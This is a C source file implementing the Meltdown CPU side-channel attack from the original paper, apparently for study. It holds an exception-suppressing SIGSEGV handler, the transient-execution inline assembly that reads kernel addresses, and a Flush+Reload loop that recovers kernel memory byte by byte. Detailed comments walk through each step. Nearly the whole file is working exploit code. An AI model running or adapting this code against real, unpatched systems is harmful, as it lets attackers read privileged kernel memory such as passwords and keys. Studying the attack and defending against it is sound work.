/*
 * meltdown.c — Core Meltdown Attack Implementation
 *
 * CK: this file implements the full Meltdown attack loop. three components:
 *
 *   1. Exception handling setup (install_signal_handler / sigsegv_handler):
 *      when the kernel address access triggers SIGSEGV, we can't let the
 *      program crash. we install a signal handler that uses siglongjmp to
 *      jump past the faulting instruction back to a safe point. this is the
 *      "exception handling" approach from paper Section 4.1.
 *
 *   2. The transient instruction sequence (inside meltdown_read_byte):
 *      the inline assembly implementing Paper Listing 2. this is the actual
 *      Meltdown moment — the illegal load that triggers the exception, and
 *      the out-of-order probe array access that encodes the secret into cache.
 *
 *   3. The covert channel receiver (also inside meltdown_read_byte):
 *      after returning from the signal handler, we call scan_probe_array()
 *      to find which cache line got loaded, recovering the secret byte.
 *
 * the whole thing is wrapped in a retry loop because the race condition is
 * probabilistic. on Intel CPUs without KPTI, the success rate is very high
 * (paper: ~99.3% per byte on i5-6200U with retries). on patched systems,
 * it's 0% because KPTI removes the kernel mapping entirely.
 *
 * paper reference: Section 5 (Meltdown), Section 4.1 (Exception Handling),
 *                  Section 4.2 (Covert Channel), Listing 2
 */

#include "meltdown.h"
#include "flush_reload.h"

#include <signal.h>
#include <setjmp.h>
#include <stdint.h>
#include <stddef.h>
#include <stdlib.h>
#include <string.h>
#include <stdio.h>
#include <inttypes.h>
#include <sys/mman.h>
#include <unistd.h>

/*
 * CK: the longjmp buffer — shared between the signal handler and the attack.
 *
 * we call sigsetjmp() right before the dangerous memory access. if SIGSEGV
 * fires (which it will, every single time we try to read a kernel address),
 * the signal handler calls siglongjmp() to restore us to just after the
 * sigsetjmp() call. this is how we survive the fault and keep running.
 *
 * why static? because the signal handler is a global callback with no way
 * to pass it custom data. the buffer has to be accessible globally.
 */
static sigjmp_buf jump_buffer;

/*
 * SIGSEGV handler — called by the kernel when the illegal memory access fires
 *
 * CK: we cannot return normally from a SIGSEGV handler because the
 * instruction that caused the fault is still "current" — returning would
 * re-execute it and trigger another SIGSEGV in an infinite loop.
 *
 * siglongjmp() escapes the signal handler entirely by restoring the saved
 * CPU state from jump_buffer. execution resumes right after the sigsetjmp()
 * call that saved that state, but now sigsetjmp() returns the value 1
 * (instead of 0) so we know we got here via the exception path.
 *
 * the (void) casts suppress unused parameter warnings — SA_SIGINFO gives us
 * fault address info in siginfo_t but we don't need it here.
 */
static void sigsegv_handler(int sig, siginfo_t *info, void *context)
{
    (void)sig;
    (void)info;
    (void)context;

    /*
     * CK: jump back to where sigsetjmp was called, returning value 1.
     * the signal mask is automatically restored (because we used sigsetjmp
     * with savemask=1), which means SIGSEGV is unblocked for the next attempt.
     */
    siglongjmp(jump_buffer, 1);
}

/*
 * install our SIGSEGV handler using sigaction
 *
 * CK: we use sigaction (not signal()) because:
 *   - SA_SIGINFO gives us the full siginfo_t struct (fault address, etc.)
 *   - no SA_RESETHAND means the handler stays installed across faults
 *   - explicit empty mask means no other signals are blocked in the handler
 *
 * called once during meltdown_init(). the handler persists until the process exits.
 */
static int install_signal_handler(void)
{
    struct sigaction sa;
    memset(&sa, 0, sizeof(sa));
    sa.sa_sigaction = sigsegv_handler;
    sa.sa_flags     = SA_SIGINFO;   /* use sa_sigaction instead of sa_handler */
    sigemptyset(&sa.sa_mask);

    if (sigaction(SIGSEGV, &sa, NULL) != 0) {
        perror("sigaction");
        return 0;
    }
    return 1;
}

/*
 * allocate the 1MB probe array and initialize everything
 *
 * CK: mmap with MAP_ANONYMOUS | MAP_PRIVATE gives us memory that:
 *   - is page-aligned (required for our probe_array[i * 4096] indexing)
 *   - has guaranteed fresh physical pages (no sharing with other allocations)
 *   - is initialized to zero (MAP_ANONYMOUS)
 *
 * we then touch every page explicitly. this "faults in" all the pages —
 * Linux uses demand paging, meaning pages aren't actually physically allocated
 * until first access. if we didn't do this, the first Flush+Reload measurement
 * for any unvisited page would be a page fault (thousands of cycles), not
 * a cache miss (~200 cycles), throwing off our threshold entirely.
 */
uint8_t *meltdown_init(void)
{
    uint8_t *probe_array;
    int i;

    probe_array = (uint8_t *)mmap(NULL,
                                   PROBE_SIZE,
                                   PROT_READ | PROT_WRITE,
                                   MAP_PRIVATE | MAP_ANONYMOUS,
                                   -1, 0);

    if (probe_array == MAP_FAILED) {
        perror("mmap");
        return NULL;
    }

    /* touch every page to ensure physical allocation (demand-paging warmup) */
    for (i = 0; i < PROBE_ENTRIES; i++) {
        probe_array[i * PROBE_PAGE_SIZE] = 1;
    }

    /* install the SIGSEGV handler so kernel faults don't crash us */
    if (!install_signal_handler()) {
        munmap(probe_array, PROBE_SIZE);
        return NULL;
    }

    return probe_array;
}

/* free the probe array */
void meltdown_cleanup(uint8_t *probe_array)
{
    if (probe_array) {
        munmap(probe_array, PROBE_SIZE);
    }
}

/*
 * ===========================================================================
 * THE CORE: meltdown_read_byte()
 *
 * CK: let me walk through exactly what happens on each attempt, because
 * this is literally the Meltdown attack and it's worth understanding precisely.
 *
 *   [A] flush_probe_array(): evict all 256 probe pages from cache.
 *       clean slate so the scan has no false positives from previous attempts.
 *
 *   [B] sigsetjmp(jump_buffer, 1): save CPU state (registers, stack pointer,
 *       signal mask). returns 0 on initial call. returns 1 if we land here
 *       via siglongjmp from the SIGSEGV handler.
 *       the savemask=1 ensures the signal mask is restored on longjmp —
 *       without this, SIGSEGV would stay blocked and we couldn't catch it
 *       in subsequent attempts.
 *
 *   [C] if sigsetjmp == 0: we're in the normal path. execute the asm.
 *
 *       --- PAPER LISTING 2 (AT&T syntax) ---
 *
 *       xorq %rax, %rax
 *         clear rax to start clean. al = 0.
 *
 *       1:  (retry label)
 *       movb (%[target]), %al
 *         LOAD A BYTE FROM THE KERNEL ADDRESS. this is ILLEGAL. the CPU
 *         has to check the supervisor bit in the page table entry, which
 *         will show "not user-accessible", and an exception will be raised.
 *         BUT: the CPU doesn't just stop here. it fetches the data from
 *         cache (or DRAM) and puts it in al speculatively. the exception
 *         is queued but not yet processed. meanwhile...
 *
 *       shlq $12, %rax
 *         multiply al by 4096 (shift left 12 bits). if secret was 0x41 ('A'),
 *         rax is now 0x41000 = 266240. this converts the byte value into
 *         a page-aligned offset into our probe array.
 *         this instruction executes OUT-OF-ORDER, speculatively.
 *
 *       jz 1b
 *         if rax is 0 (secret was 0x00), jump back and retry.
 *         zero-bias: sometimes the CPU returns 0 when the load stalls
 *         instead of the actual value. the retry loop spins until we get
 *         a non-zero value OR the exception terminates us. the loop body
 *         runs entirely in the transient execution window.
 *
 *       movq (%[probe], %rax, 1), %rbx
 *         THE KEY INSTRUCTION. access probe_array[secret * 4096].
 *         this loads probe page #secret into L3 cache (and L1/L2 too).
 *         this access is TRANSIENT — it executes out-of-order and its
 *         result (%rbx) is never committed to architectural state.
 *         but the CACHE STATE is permanently altered. the page is cached.
 *         that's the entire trick. the cache outlives the transient window.
 *
 *       --- END OF PAPER LISTING 2 ---
 *
 *       after the movb's exception is finally processed, the reorder buffer
 *       is flushed. rax, rbx are rolled back to their pre-fault values.
 *       SIGSEGV fires. sigsegv_handler() calls siglongjmp().
 *
 *   [D] we're back after sigsetjmp (now returns 1). call scan_probe_array().
 *       it times all 256 probe pages. exactly one should be fast (the one
 *       that was loaded by the transient movq). that index = secret byte.
 *
 *   [E] accumulate scores[result]++. if any value reaches CONFIDENCE_THRESHOLD,
 *       return it immediately. otherwise loop.
 *
 *   [F] after all retries, return the highest-scored value (majority vote),
 *       or -1 if nothing registered at all.
 *
 * paper reference: Section 5.1 (Steps 1-3), Listing 2, Section 5.2 (zero-bias)
 * ===========================================================================
 */
int meltdown_read_byte(uint64_t target_addr, uint8_t *probe_array)
{
    int scores[PROBE_ENTRIES];
    int i, best_idx, best_score;

    memset(scores, 0, sizeof(scores));

    for (i = 0; i < MAX_RETRIES; i++) {

        /* [A] flush probe array — clean state before each attempt */
        flush_probe_array((volatile uint8_t *)probe_array);

        /*
         * [B] + [C]: save CPU state, then execute the transient sequence.
         *
         * sigsetjmp returns 0 first time (normal path, go into the asm).
         * sigsetjmp returns 1 after siglongjmp (exception path, skip asm, go scan).
         */
        if (sigsetjmp(jump_buffer, 1) == 0) {

            /*
             * THE TRANSIENT INSTRUCTION SEQUENCE
             * Paper Section 5.1, Listing 2 — implemented in AT&T inline asm
             *
             * Input operands:
             *   %[target] = target_addr (the kernel address we want to read)
             *   %[probe]  = probe_array (our 1MB covert channel buffer)
             *
             * Clobbers: rax (holds secret byte temporarily), rbx (probe access),
             *           memory (because we're doing wild memory accesses)
             *
             * CK: "memory" in the clobber list prevents the compiler from
             * moving any memory operations across this asm block. critical
             * because we need the probe array flush BEFORE this runs, not
             * potentially reordered to happen after.
             */
            asm volatile (
                /* clear rax — start with al = 0 */
                "xorq %%rax, %%rax\n\t"

                /* --- retry loop start --- */
                "1:\n\t"

                /*
                 * Step 1 (paper): load secret byte from kernel address.
                 * THIS IS THE ILLEGAL ACCESS.
                 * al = *target_addr (kernel byte, will cause SIGSEGV)
                 * the CPU loads the data speculatively despite the violation.
                 */
                "movb (%[target]), %%al\n\t"

                /*
                 * Step 2 (paper): convert byte to page offset.
                 * rax = al * 4096  (shift left by 12 bits)
                 * now rax is an index into probe_array at page granularity.
                 */
                "shlq $12, %%rax\n\t"

                /*
                 * zero-bias mitigation (paper Section 5.2):
                 * if rax == 0 (secret was 0x00 OR CPU returned 0 due to stall),
                 * jump back and retry. the retry races against the exception.
                 */
                "jz 1b\n\t"

                /*
                 * Step 2 continued (paper): the transient cache encoding.
                 * ACCESS probe_array[secret * 4096].
                 * this SPECULATIVELY loads probe page #secret into cache.
                 * the result in rbx is never committed (exception fires),
                 * but the cache state IS permanent. that's Meltdown.
                 */
                "movq (%[probe], %%rax, 1), %%rbx\n\t"

                : /* no output operands — side effect is microarchitectural */
                : [target] "r" (target_addr),
                  [probe]  "r" (probe_array)
                : "rax", "rbx", "memory"
            );
        }

        /*
         * [D] we land here via siglongjmp (sigsetjmp returned 1).
         * the exception has been handled. probe array state was modified
         * by the transient execution (if the race was won). scan it now.
         */

        /* [E] scan and accumulate scores */
        {
            int result = scan_probe_array((volatile uint8_t *)probe_array);

            /*
             * CK: skip result == 0. even with the in-asm retry loop, we
             * still get some spurious 0-byte hits due to the zero-bias.
             * the paper explicitly handles this case: in scan_probe_array
             * we skip index 0 is handled in the retry logic, but we still
             * filter it here as an extra safety net.
             */
            if (result > 0) {
                scores[result]++;

                /* early exit: if we're confident, return immediately */
                if (scores[result] >= CONFIDENCE_THRESHOLD) {
                    return result;
                }
            }
        }
    }

    /* [F] return best-scoring value, or -1 if nothing registered */
    best_idx   = -1;
    best_score = 0;
    for (i = 1; i < PROBE_ENTRIES; i++) {   /* start at 1, skip zero-bias */
        if (scores[i] > best_score) {
            best_score = scores[i];
            best_idx   = i;
        }
    }

    return (best_score > 0) ? best_idx : -1;
}

/*
 * read multiple bytes using Meltdown
 *
 * CK: straightforward iteration over meltdown_read_byte. we mark failed
 * reads as 0xFF matching the paper's "XX" notation for unreadable bytes
 * in the memory dump listings (Listing 3 and 4 in the paper).
 */
size_t meltdown_read_buffer(uint64_t target_addr,
                             uint8_t  *output,
                             size_t    len,
                             uint8_t  *probe_array)
{
    size_t i;
    size_t successful = 0;

    for (i = 0; i < len; i++) {
        int val = meltdown_read_byte(target_addr + i, probe_array);

        if (val >= 0) {
            output[i] = (uint8_t)val;
            successful++;
        } else {
            output[i] = 0xFF;   /* unknown — not readable */
        }

        /* progress indicator for long reads */
        if (len > 16 && (i % 16) == 0) {
            fprintf(stderr, "\r[reading] 0x%016" PRIx64 " (%zu/%zu bytes) ",
                    target_addr + i, i, len);
            fflush(stderr);
        }
    }

    if (len > 16) {
        fprintf(stderr, "\n");
    }

    return successful;
}

/*
 * self-test the Flush+Reload primitive with known user-space values
 *
 * CK: this test asks a simple question: if we manually do what the transient
 * instruction would do (access probe_array[secret * 4096]), can we recover
 * the secret via the scan? if yes, the timing threshold and the clflush
 * instruction are working correctly on this hardware.
 *
 * this is purely user-space. no kernel addresses, no exceptions, no Meltdown.
 * just "encode a value in cache, then decode it via timing". if this works,
 * the side channel is ready. the actual Meltdown attack just gets the kernel
 * to do the encoding step for us via transient execution.
 */
int selftest_flush_reload(uint8_t *probe_array)
{
    /* test several different byte values spread across the range */
    uint8_t test_values[] = {1, 42, 100, 127, 200, 255};
    int num_tests = (int)(sizeof(test_values) / sizeof(test_values[0]));
    int correct = 0;
    int i;

    for (i = 0; i < num_tests; i++) {
        uint8_t secret = test_values[i];

        /* step 1: flush probe array (same as Meltdown does before each attempt) */
        flush_probe_array((volatile uint8_t *)probe_array);

        /*
         * step 2: simulate what the transient instruction would do.
         * access probe_array[secret * 4096] — this is a NORMAL access here,
         * no transient execution. we're just verifying the measurement works.
         */
        volatile uint8_t dummy = probe_array[(uint64_t)secret * PROBE_PAGE_SIZE];
        (void)dummy;

        /* step 3: scan — should recover secret */
        int recovered = scan_probe_array((volatile uint8_t *)probe_array);

        if (recovered == (int)secret) {
            correct++;
        } else {
            fprintf(stderr, "[selftest] FAIL: encoded %d, recovered %d\n",
                    (int)secret, recovered);
        }
    }

    return (correct == num_tests) ? 1 : 0;
}
